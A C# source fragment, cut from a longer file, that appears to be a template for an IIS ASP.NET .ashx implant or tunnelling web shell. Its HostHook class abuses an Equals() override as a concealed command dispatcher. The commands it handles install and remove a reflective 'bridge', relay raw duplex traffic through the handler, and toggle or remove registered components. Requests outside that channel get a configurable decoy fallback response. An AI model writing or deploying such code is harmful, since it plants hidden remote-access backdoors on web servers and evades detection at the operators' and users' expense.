&&string.Equals(current.SiteBaseID,activeSiteBaseID,StringComparison.OrdinalIgnoreCase);
items[i]=new ContainerRegistration(current.Component,active,current.Managed,current.SiteBaseID);
}
return items;
}
}
internal static bool ContainerSetEnabled(object component,bool enabled){
if(component==null)return false;
PropertyInfo property=component.GetType().GetProperty("Enabled",BindingFlags.Instance|BindingFlags.Public|BindingFlags.NonPublic);
if(property==null||!property.CanWrite||property.PropertyType!=typeof(bool))return false;
property.SetValue(component,enabled,null);return true;
}
internal static bool ContainerRemoveRegistration(object component){
if(component==null)return false;
lock (ContainerSync){
for(int i=0;i<ContainerRegistrations.Count;i++)if(object.ReferenceEquals(ContainerRegistrations[i].Component,component)){ContainerRegistrations.RemoveAt(i);return true;}
return false;
}
}
static object Adapter(HttpContext context){
if(context==null)return null;
object bridge=_streamBridge;if (bridge==null)return null;
Type adapterType=bridge.GetType().GetNestedType("HostAdapter");
return Activator.CreateInstance(adapterType,new object[]{context});
}
static bool HandleDuplex(HttpContext context,byte[]wire,byte[][]ack){
HttpContext effective=context??_containerContext??HttpContext.Current;
if(effective==null)return false;
object bridge=_streamBridge;object adapter=Adapter(effective);
return bridge!=null&&adapter!=null&&bridge.Equals(new object[]{"handle_duplex",wire,adapter,DuplexFormat(),ack});
}
static object[] DuplexFormat(){return %DUPLEX_FORMAT%;}
static void WriteResponse(HttpContext context,byte[]outWire)
{
%ASHX_WRITE_RESPONSE%
}
static void WriteFallback(HttpContext context){
if(context==null)return;
context.Response.Clear();context.Response.StatusCode=%FB_STATUS%;%FB_TYPE%context.Response.Write(%FB_BODY%);
}
internal sealed class HostHook{
object boundConnector;string siteBaseID="";
internal object BoundConnector{get{return boundConnector;}}
internal string SiteBaseID{get{return siteBaseID;}}
internal void Bind(object connector,string value){boundConnector=connector;siteBaseID=value??"";}
public override bool Equals(object value){
object[]args=value as object[];if (args==null||args.Length==0)return false;
string action=args[0]as string;
if (action=="install_ashx_bridge"&&args.Length==2){
object active=Connector;if (active==null||!(args[1]is Type))return false;
object previous=_streamBridge;_streamBridge=null;if(previous!=null)try{previous.Equals(new object[]{"shutdown"});}catch{}
object bridge=Activator.CreateInstance((Type)args[1]);if (!bridge.Equals(new object[]{"init",active}))return false;_streamBridge=bridge;return true;
}
if (action=="uninstall_bridge"){
object bridge=_streamBridge;_streamBridge=null;if (bridge!=null)bridge.Equals(new object[]{"shutdown"});return true;
}
if (action=="container_context"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];if(outArgs.Length<2)return false;
HttpContext context=_containerContext;outArgs[0]=context;outArgs[1]=null;return context!=null;
}
if (action=="container_registrations"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];if(outArgs.Length<1)return false;
outArgs[0]=ContainerRegistrationSnapshot(this);return true;
}
if (action=="container_host_kind"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];if(outArgs.Length<2)return false;
outArgs[0]="iis_aspnet";outArgs[1]=siteBaseID.Length==0?SiteID:siteBaseID;return true;
}
if (action=="container_enable"&&args.Length==3)return ContainerSetEnabled(args[1],args[2] is bool&&(bool)args[2]);
if (action=="container_remove_registration"&&args.Length==2)return ContainerRemoveRegistration(args[1]);
return false;
}
public override int GetHashCode(){return 0;}
}
`
